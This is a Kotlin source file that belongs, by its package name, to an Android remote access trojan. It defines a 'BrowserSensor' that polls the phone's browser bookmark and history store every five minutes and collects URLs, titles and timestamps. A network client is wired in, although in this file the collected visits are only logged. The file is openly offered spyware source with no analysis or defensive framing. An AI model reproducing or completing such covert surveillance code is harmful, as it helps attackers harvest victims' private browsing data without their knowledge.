package com.rudrax.rat.sensors

import android.content.Context
import android.database.Cursor
import android.provider.Browser
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.BrowserVisit
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class BrowserSensor(private val context: Context, private val apiClient: ApiClient) {

    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false

    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncHistory()
                delay(300000)
            }
        }
    }

    fun stop() {
        isRunning = false
        scope.cancel()
    }

    @Suppress("DEPRECATION")
    private suspend fun syncHistory() = withContext(Dispatchers.IO) {
        try {
            val visits = mutableListOf<BrowserVisit>()
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())

            // Browser.BOOKMARKS_URI is deprecated but still works for reading bookmarks
            val cursor: Cursor? = try {
                context.contentResolver.query(
                    Browser.BOOKMARKS_URI,
                    arrayOf(
                        Browser.BookmarkColumns.URL,
                        Browser.BookmarkColumns.TITLE,
                        Browser.BookmarkColumns.DATE
                    ),
                    null,
                    null,
                    Browser.BookmarkColumns.DATE + " DESC"
                )
            } catch (e: Exception) {
                null
            }

            cursor?.use {
                while (it.moveToNext()) {
                    val url = it.getString(0) ?: continue
                    val title = it.getString(1) ?: ""
                    val date = it.getLong(2)

                    visits.add(
                        BrowserVisit(
                            url = url,
                            title = title,
                            timestamp = sdf.format(Date(date))
                        )
                    )
                }
            }

            if (visits.isNotEmpty()) {
                android.util.Log.d("BrowserSensor", "Synced ${visits.size} browser visits")
            } else {
                android.util.Log.d("BrowserSensor", "No visits to sync")
            }
        } catch (e: Exception) {
            android.util.Log.e("BrowserSensor", "Error syncing browser history", e)
        }
    }
}